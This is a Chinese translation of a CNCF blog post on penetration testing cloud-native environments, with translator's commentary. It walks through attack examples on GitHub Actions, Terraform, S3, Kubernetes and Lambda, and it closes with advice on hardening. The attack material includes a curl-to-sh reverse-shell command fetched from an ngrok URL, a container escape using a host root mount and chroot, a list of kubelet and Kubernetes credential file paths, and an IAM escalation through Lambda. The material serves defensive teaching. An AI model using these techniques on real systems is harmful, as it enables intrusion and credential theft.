# 破解云端：用 VAPT 方法论攻破云原生环境

> 原文标题：Codebreaking clouds: hacking cloud native environments through VAPT mastery
> 原文链接：https://www.cncf.io/blog/2023/12/13/codebreaking-clouds-hacking-cloud-native-environments-through-vapt-mastery/
> 发布日期：2023-12-13
> 原文作者：Simone Ragonesi

---

## 核心要点

- 云原生基础设施的边界已经从物理机柜迁移进代码，变得更薄、更抽象、更难识别，安全必须从 day zero 起按第一性原则规划，靠事后补边界不管用。
- VAPT 是两个阶段而不是一个动作：Vulnerability Assessment 只负责识别弱点，Penetration Testing 才在授权范围内实际利用；CSPM 只是 VAPT 中 VA 那一半的子集。
- 文章用五个真实案例说明攻击面有多分散：GitHub Actions、Terraform、aws S3、Kubernetes（容器逃逸与 ServiceAccount）、AWS Lambda。
- 一条完整杀伤链可以跨域串联：拿到 CI runner 的 shell 就能外带环境变量里的 AWS 密钥，泄露的 access key 又能把「S3 公有读」升级成整个账号的提权与横向移动。
- 一个恶意 Terraform provider 或一个 external data source，就能让 `terraform plan` 变成任意代码执行——评审 IaC 清单要和评审业务代码同等严格。
- 防守侧的共同解不是买某个工具，而是最小权限 RBAC + 运行时安全 + 准入控制，加上持续而非一次性的评估。

## 导读

本文是一线渗透测试团队对「云原生 VAPT」的实战复盘。作者先拆清 VAPT 的两个阶段、三种视角与收益，再指出云时代真正变的是什么：边界不再是防火墙，而是每一条 CI 流水线、每一份 Terraform 代码、每一个 bucket ACL 和每一个 ServiceAccount。接着用五个异质案例（供应链、IaC、S3、Kubernetes、FaaS）演示攻击者怎么从看似无害的配置一路走到提权与横向移动。读完你会拿到一件事：这五类入口各自应该加固在哪一层。

---

*通过具体实例，了解关于云原生漏洞评估与渗透测试（VAPT）你需要知道的一切。*

## 引言

这篇文章要进入的是**云原生 VAPT** 的领域：探讨它的**目的、方法论，以及保障云原生环境安全的意义**。

当企业真正开始使用云计算的能力时，它们同时也暴露在一整套新的漏洞与威胁之下。

理解并缓解这些风险，是保护敏感信息、保证现代数字基础设施具备韧性的前提。

## 什么是 VAPT？

VAPT 是 **Vulnerability Assessment and Penetration Testing**（漏洞评估与渗透测试）的缩写。它是一套**综合性的安全测试方法论**，用来发现计算机系统、网络与应用中的漏洞和弱点。

它由两个宏观阶段构成：

- **漏洞评估（Vulnerability Assessment）** 阶段对目标系统做扫描与评估，找出潜在漏洞。这可以包括网络扫描、系统画像与漏洞扫描。其目标是找出任何可能被攻击者利用的弱点。
- **渗透测试（Penetration Testing）** 阶段在漏洞被识别之后开始。这一步主动尝试利用已识别的漏洞，以获得未授权访问或执行恶意操作。

{{< figure src="/images/posts/cncf/636-codebreaking-clouds-hacking-cloud-native-environments-through-vapt-mastery/02-vapt-phases.svg"
    caption="VAPT 的两个宏观阶段：VA 只产出「可能是弱点」的清单，PT 才在获得授权的范围内实际利用并取证。" >}}

## VAPT 的类型

基于目标、需求与使用场景，**VAPT 有三种类型**可选。先快速过一遍，再看这套方法论带来的收益。

### 白盒测试（White Box Testing）

在这种评估中，客户会提供服务器信息、网络细节、操作系统规格、应用细节、协议，甚至应用或系统用户的凭据。
这类检查的首要目标是**识别组织内部的威胁**，特别是由公司人员行为引发的那些。

### 黑盒测试（Black Box Testing）

在这种检查中，客户不提供关于其网络、应用或系统的任何前置信息。

这项评估的主要目标是**确认来自外部的漏洞**，并分析外部恶意行为者会如何利用这些漏洞入侵系统。

### 混合测试（Hybrid Testing）

这种测试是白盒与黑盒的**混合**，其范围是**同时探查内部与外部的威胁或漏洞**，确保无论攻击来自哪一侧都能被防住。

## VAPT 的收益

VAPT 是组织**主动识别并处置安全风险**的重要流程，能带来若干具体好处：

- **主动威胁检测**：VAPT 在攻击者利用之前发现漏洞，让你比网络威胁快一步。
- **节省成本**：预防泄露比处理泄露的后果更划算。VAPT 降低财务损失与监管罚款的风险。
- **提升声誉**：保护客户数据、维持可用性可以建立信任。扎实的安全态势会提升品牌声誉。
- **合规**：VAPT 帮助满足监管与合规要求，确保云基础设施符合行业标准。

## 云中的 VAPT

在当今快速演进的数字图景里，**组织越来越多地采用云原生架构与流程**，以获取**可扩展性、灵活性与可复现性**带来的好处。

**基础设施越来越分散**在本地站点与多家云厂商之间（混合云），而**边界正变得更薄、更抽象、更难识别**。

基础设施的形态已经越出传统的物理边界，转进了代码的领域。在这种动态状态下，软件定义架构内部的边界越来越模糊，系统进入持续变化的状态。**这一转变带来了新的挑战，尤其在网络安全与数据隐私领域**。为动态的、持续演进的系统提供安全保障是一项艰巨任务，需要**从 day zero 就开始的第一性原则推理与持续规划**。

> 💡 **译注**：为什么「边界变薄」反而更难防？传统边界是一道可以被枚举、加固、监控的关口——守住它，剩下的就是内网。云原生把边界拆成了无数个权限相等的入口：一个 Pod 的 ServiceAccount token、一条 CI 流水线的工作流、一个能执行代码的 Terraform provider、一个公开可读的 bucket ACL。安全团队无法再靠「守住一个点」覆盖全局，只能改成按身份与权限建模，逐一回答「谁在什么条件下能做什么」。这也是后文每个案例都归结到「最小权限」的原因。

### 云安全态势管理（CSPM）

Cloud Security Posture Management 简称 **CSPM**，是一组安全工具与实践，目的是**确保云资源与服务的配置是安全的**。
它可以被视为**一套完整 VAPT 策略中必不可少的子集**，重点落在 VA（漏洞评估）这一侧。

它通过**监控云基础设施**来发现错误配置、漏洞，以及不符合安全最佳实践与行业监管要求之处。

**CSPM 工具通过提供潜在风险的可见性并给出修复建议，帮助组织在云环境中维持扎实的安全态势。**

市面上有多种提供实时 CSPM 能力的 SaaS 方案（软件即服务），其中之一是 [Sysdig Secure](https://sysdig.com/solutions/cspm/?ref=blog.sighup.io)。

这类工具对公司而言是**很有价值的资产**；但它们的一个缺点在于许可费用往往相当昂贵，使许多小企业和初创公司难以承受。
在 [SIGHUP](https://sighup.io/?ref=blog.sighup.io) 的云原生安全团队里，我们自研了一套**多租户 CSPM 工具**。
该工具兼容 aws、gcp 与 azure，设计用于生成**月度 CSPM 报告**，便于与客户开展协作讨论，并基于共同认知制定修复计划。

> 💡 **译注**：为什么强调 CSPM 只覆盖 VA 那一半？因为它回答的是「配置是否符合基线」，看的是状态而不是行为：bucket 是否公开、Pod 是否以 root 运行、RBAC 是否过宽。它能告诉你门没锁，但不会真的推门进去看看能不能拿走东西——后者才是渗透测试。把 CSPM 当成交付了 VAPT，就会漏掉「两个合规配置组合起来是否构成一条利用链」这类问题，而本文后面的 S3 案例正是这种组合。

### 云原生 VAPT：实战案例

这一段会深入几个真实的、**异质的案例，演示如何在云原生环境中开展渗透测试与攻击**。
需要说明的是，执行这类操作的人通常被称为**道德黑客或白帽黑客**。

他们与恶意行为者的区别在于：**他们已经从系统所有者与相关方获得了正式许可**来开展这类活动，目的是提升安全性而不是造成损害。

尽管如此，道德黑客使用的工具与技术，与恶意黑客所用的相似（只是破坏性更小）：要成为一名出色的渗透测试者，必须对对手思维与当前最先进的技术有全面理解。

{{< figure src="/images/posts/cncf/636-codebreaking-clouds-hacking-cloud-native-environments-through-vapt-mastery/01-attack-surface.svg"
    caption="云原生 VAPT 的五个攻击面：同一套目标导向的方法，落在 CI/CD、IaC、对象存储、Kubernetes 与 FaaS 这五个权限各异的入口上。" >}}

### SDLC 与供应链

先从软件开发生命周期（**SDLC**）开始。
随着「左移」（shift left）范式让安全不断向开发阶段前移，**攻击者也在越来越多地把目标对准 SDLC 的早期阶段**。近年来，供应链攻击的数量急剧上升。

**恶意行为者越来越关注版本控制系统与 CI/CD 流水线。**

全球使用最广的版本控制系统（**VCS**）之一是 [GitHub](https://github.com/?ref=blog.sighup.io)。它托管着成千上万个被广泛采用、举足轻重的开源项目，比如 [Kubernetes](https://github.com/kubernetes/kubernetes?ref=blog.sighup.io)。因此，黑客想方设法渗透这些软件的**持续集成/持续部署**流程是常态，其中 [GitHub Actions](https://github.com/features/actions?ref=blog.sighup.io) 尤其受关注。举个例子：一个已经拿到 GitHub Actions 编辑权限的攻击者，可以修改其中一个 action，让它在某个 CI 步骤内执行反向 shell。

这个被修改的步骤，目的是取得并执行一段**反向 shell 脚本**。
反向 shell 允许从目标机器（也就是运行这个 GitHub Actions workflow 的机器）回连到 URL 中指定的机器。在这个例子里，它是一条 shell 命令：用 `curl` 从 `https://reverse-shell.sh/2.tcp.ngrok.io:15217` 下载脚本，再管道给 `sh` 执行。`sh -c` 用来在子 shell 中运行该命令。

一旦在流水线 runner 里拿到了 shell，攻击者就能轻易外带存放在 action runner 环境变量里的 AWS 密钥。同样的技术也可以用来与 **command and control** 服务器通信。这个例子说明了在 CI/CD 引擎与工作流上做评估与渗透测试有多关键，尤其是在维护关键开源项目时。对整个供应链做彻底评估同样重要，可以借助 [S2C2F](https://blog.sighup.io/supply-chain-security-framework/) 这类成熟框架。

> 💡 **译注**：为什么 CI runner 是性价比最高的目标？因为一台 runner 通常同时握着四样东西：源码、构建产物、发布凭据、以及部署目标云的长期密钥。但在大多数组织的心智模型里，它只是「构建机器」，不是生产资产——于是它经常既没有 EDR，也没有网络分区，还能自由访问内网制品库与云 API。攻击者拿下它，等于一步同时站到供应链上游（可以污染所有下游用户）和部署下游（可以直接推恶意镜像）。这也是为什么本文把 SDLC 而不是运行时放在第一个讲。

### 基础设施即代码

基础设施即代码（**IaC**）**是现代软件开发与系统管理中的核心概念**，强调用声明式或命令式脚本来自动化基础设施组件的供给与管理。

这种方法让开发与运维团队能以一致、可重复的方式定义并部署服务器、网络、存储等基础设施元素。
**保护 IaC 代码的意义，在于它充当整个基础设施的蓝图。**
随着组织越来越多地采用云服务与动态环境，**IaC 脚本中的漏洞可能导致严重的安全风险，包括未授权访问、数据泄露或服务中断**。在 IaC 领域，[Terraform](https://www.terraform.io/?ref=blog.sighup.io) 是一个被广泛采用且功能强大的工具。Terraform 是一个供给（provisioning）工具，允许用户用声明式配置语言定义和管理基础设施。

考虑到借助 Terraform、并采用 [GitOps](https://about.gitlab.com/topics/gitops/?ref=blog.sighup.io) 方式，可以集中管理整个云基础设施，保护这些代码就变得极其关键。

下面是一个 Terraform 被用于恶意目的的例子。

个人可以创建自定义的 Terraform provider，并把它发布到 [Terraform Registry](https://registry.terraform.io/?ref=blog.sighup.io) 上。另一种做法是尝试从私有 registry 拉取一个自定义 provider。

恶意行为者可能遵循的流程是：

1. 开发一个能执行恶意代码的自定义 provider，比如窃取凭据或客户数据。
2. 把该 provider 上传到 Terraform Registry。
3. 在某个功能分支的 Terraform 代码里引入该 provider。
4. 为该功能分支提交一个 pull request。

由于 provider 在初始化（init）时被实例化，并在 plan 阶段执行某些代码，任意代码执行就成为可能。

攻击者利用 Terraform 的另一种方式，是使用 Terraform 的 external provider——它充当 Terraform 与外部应用之间的桥梁。

借助 external data source，可以在 plan 阶段执行自定义代码。

在 Terraform 配置文件中嵌入一段调用 external data source 的配置，就会在运行 `terraform plan` 命令时触发一个反向 shell 的执行。

这些例子说明：对基础设施即代码（IaC）清单做恰当的评估与渗透测试，是任何健壮、安全的基础设施的基础。

### aws S3

[**S3**](https://aws.amazon.com/pm/serv-s3?ref=blog.sighup.io) **是使用最广的 AWS 服务之一**，理由充分：S3 提供了弹性、厂商无关、分布式的云存储方案。通过 S3，可以存储并提供媒体文件、静态网页、OCI 镜像、二进制、文本文件等等。然而，**S3 也可能是一把双刃剑——如果没有正确配置，它会带来显著的安全风险**。下面用一个错误配置的例子看看它能有多危险。

假设一个客户要求我们对可通过 URL `https://greatwebservice.io` 访问的 Web 服务做黑盒 VAPT。第一步是执行 DNS 查询。

接着对该 IP 地址做反向 DNS 解析（这类信息收集活动也可以用 [Shodan](https://www.shodan.io/?ref=blog.sighup.io)）：

可以看到，这个 Web 服务很可能是一个通过 aws S3 暴露的静态网页。

我们试着用 [aws cli](https://aws.amazon.com/cli/?ref=blog.sighup.io) 列出它的内容：

我们运气特别好：尽管本地的 aws cli 并没有用客户的账号认证，我们仍然能列出那个 bucket 的内容。很可能客户缺少一套健壮的**云安全态势管理**策略，也没意识到这个 bucket 被配置了过于宽松的授权，以致任何已认证的 AWS 客户端（来自任意 AWS 账号）都可能访问该 bucket。

此外，我们还发现 bucket 里存在一个 `.git` 仓库。这值得关注，因为它给了我们机会把内容下载到本地，进而翻查 Git 历史。

我们注意到 Git 历史里有一条非常可疑的 commit message：
*Deleted AWS keys*

这让我们怀疑在那个 commit 里也许能找到 AWS 密钥。
于是我们检出那个具体的 commit 来验证假设：

我们看到了 `access_keys.txt` 文件，查看后发现里面有一对 aws 密钥。
现在可以导入它们，并用 aws cli 验证是否可用：

可以看到，我们已经假扮成一个新的 IAM 用户，并且能够列出此前无法访问的 bucket。
从这里开始，我们可以继续渗透测试流程，在客户的 AWS 账号里实现进一步的**提权**与**横向移动**。

这个例子再次强调了**为云服务配置实施健壮加固措施的极端重要性**，也强调了永远不要把密钥提交进 Git 仓库。

### Kubernetes

Kubernetes 已经成为**任何真正值得称道的云原生基础设施事实上的心脏**。
它是一个开源项目，被全球各种规模的组织广泛采用。
鉴于它在当代 IT 基础设施中的核心地位，有效地保护它不可或缺。

**CRI** 是 *Container Runtime Interface*（容器运行时接口）的缩写，是容器运行时（例如 docker、containerd、rkt）与 Kubernetes 容器管理系统之间的接口。
它让 Kubernetes 与底层容器运行时解耦，使用户可以在不影响 Kubernetes 部署的前提下选择不同的运行时。
一个**已经成功渗透进 Kubernetes 集群上某个 Pod 的攻击者，可能尝试容器逃逸，突破容器的受限上下文，直接获得底层节点的访问权**，命令类似这样：

我们拆开看这条命令里的关键部分：

- `-v /:/mnt`：把宿主机的根文件系统（`/`）挂载到容器内的 `/mnt` 目录。这实际上让容器获得了整个宿主机文件系统的访问权。
- `chroot /mnt sh`：把容器的根目录切换到 `/mnt`，并启动一个新的 shell（`sh`）。

如果你成功逃出了容器，就会在节点上发现不少有意思的东西：

- 容器运行时进程（此例中是 Docker）
- 节点上运行的其他 pod/容器，值得进一步利用（token 的访问范围更大）
- 对文件系统与整个操作系统的完整访问
- 正在运行的服务，例如 Kube-Proxy 与 Kubelet，其配置文件位于：
- `/var/lib/kubelet/kubeconfig`
- `/var/lib/kubelet/kubelet.conf`
- `/var/lib/kubelet/config.yaml`
- `/var/lib/kubelet/kubeadm-flags.env`
- `/etc/kubernetes/kubelet-kubeconfig`

你还会找到其他常见的 Kubernetes 文件：

- `$HOME/.kube/config`（用户配置）
- `/etc/kubernetes/kubelet.conf`（常规配置）
- `/etc/kubernetes/bootstrap-kubelet.conf`（引导配置）
- `/etc/kubernetes/manifests/etcd.yaml`（etcd 配置）
- `/etc/kubernetes/pki`（Kubernetes 密钥）

Kubernetes 攻击的另一个例子是**导出被攻陷的 service account，利用加固不足的基于角色的访问控制（RBAC）**。例如，如果存在一个被授予集群资源「管理员」权限的 service account，而对手设法在集群内部署了一个 Pod，他们就能用类似下面的清单把这个 service account 导出：

被导出的 service account 随后可以被攻击者利用，在集群中获得更强的持久化能力，并推进恶意活动。例如，部署用于加密货币挖矿的应用。

**对 Kubernetes 集群做恰当的加固，应该成为任何安全团队的绝对优先事项。**
建立健壮的基于角色的访问控制策略、实施恰当的追踪、监控与运行时安全，并利用 service mesh 与[准入控制器](https://blog.sighup.io/strengthening-supply-chain-security-with-opa-and-gatekeeper/)，都是必不可少的。

### FaaS

Function as a Service（**FaaS**）**是一种云计算范式，它使得针对特定事件执行单个函数或代码片段成为可能，而开发者无需管理底层基础设施**。
FaaS 把服务器供给、扩缩容与维护的复杂性抽象掉，让开发者只需专注于编写离散的功能单元。
每个函数由事件触发（例如 HTTP 请求或数据变化），并以无状态的方式独立执行。
FaaS 架构带来**可扩展性、成本效率与快速开发**，使其成为工作负载波动、需要快速事件驱动响应的应用的理想选择。
主流的 FaaS 提供方包括 *AWS Lambda*、*Azure Functions* 和 *Google Cloud Functions*。

在 AWS Lambda 这一侧，一个拥有足够权限（例如 `lambda:CreateFunction`、`iam:PassRole` 等）的攻击者，可以直接滥用 Lambda 函数角色的权限。
如果这个 Lambda 角色拥有足够的权限，它就能被用来给某个人授予管理员权限；看下面的例子：

这个 lambda 使用 [IAM](https://aws.amazon.com/iam/?ref=blog.sighup.io) 客户端，把 *AdministratorAccess* 策略附加到指定的 IAM 用户上。
这里 IAM 用户由用户名 *username* 标识，策略则通过其 ARN（Amazon Resource Name）引用，该策略授予完全的管理员访问权。

**保护 Function as a Service（FaaS）**平台（例如 AWS Lambda）**之所以至关重要，有几个关键原因**。
首先，FaaS 环境为响应事件而执行离散的 serverless 函数，如果没有妥善保护，就容易受到安全漏洞影响。
由于这些函数常常处理敏感数据、执行关键操作，任何失陷都可能导致未授权访问、数据泄露或服务中断。
其次，FaaS 依赖共享基础设施，缺少足够的安全措施时，在多租户环境中一个失陷的函数可能影响其他函数。
此外，保护 FaaS 对于缓解代码注入或权限提升等恶意活动的风险也是必要的——这些活动可能利用代码执行环境中的漏洞。

以上所有例子都凸显了云原生架构与技术栈的异质性，强调了**全面、整体视角的必要性**。
我们进一步说明了为健壮的安全策略与基于角色的访问控制做早期规划的关键重要性，并遵循最小权限原则。

最后，我们阐明了通过漏洞评估与渗透测试持续检验系统安全的意义：
安全是一个持续的过程，而不是一次性的工作。

### SIGHUP 的云原生 VAPT 服务

在 [SIGHUP](https://sighup.io/?ref=blog.sighup.io)，我们的专长覆盖从漏洞评估到渗透测试的广泛范围，并**专门面向云原生环境量身定制**。
凭借对云原生基础设施安全复杂性的深刻理解，我们是陪你走完云原生安全旅程每个阶段的理想伙伴。
我们**专职的云安全团队**能够细致地**识别并处理你基于云的系统中的漏洞**，确保形成健壮、有韧性的安全态势。
借助我们的全面服务，你可以自信地穿行于不断演变的云原生安全图景，因为你知道自己的数字资产已经对潜在威胁做好了加固。

**你觉得我们在测试与保护你的云原生环境上能帮到你吗？**[**联系我们**](https://sighup.io/?ref=blog.sighup.io)

---

## 总结

- **VAPT 的价值在「验证」而不是「扫描」。** 扫描器给出的是可能性清单，渗透测试给出的才是「已经能被利用」的证据；两者之间的差距，往往就是团队长期不修的那批告警。
- **云原生把攻击面从「一个边界」拆成「五个入口」。** CI/CD、IaC、对象存储、Kubernetes、FaaS 各有各的权限模型，任何一处配置错误都可能被升级成账号级失陷，防守必须逐面覆盖而不能只守一层。
- **杀伤链是跨域的。** 本文 S3 案例的链路是：错误配置 → 信息泄露 → Git 历史 → 密钥 → IAM 提权。单点看每步都不致命，串联起来就是完整入侵——这也是「纵深防御按身份建模」的由来。
- **IaC 与 CI 工作流应当视同生产代码评审。** provider、external data source、action 都是可执行代码的载体，`terraform plan` 和 CI 步骤执行的是别人写的代码，评审与权限约束缺一不可。
- **Kubernetes 的两个高频失分点：** 一是 Pod 拿到过高权限导致容器逃逸可直达节点；二是 ServiceAccount 过宽加上可自由部署 Pod，等于把集群凭据交出去。
- **安全是持续过程，不是一次项目。** 环境在变、配置在变、依赖在变，唯一稳定的做法是把评估变成周期性动作，并让最小权限成为默认值。
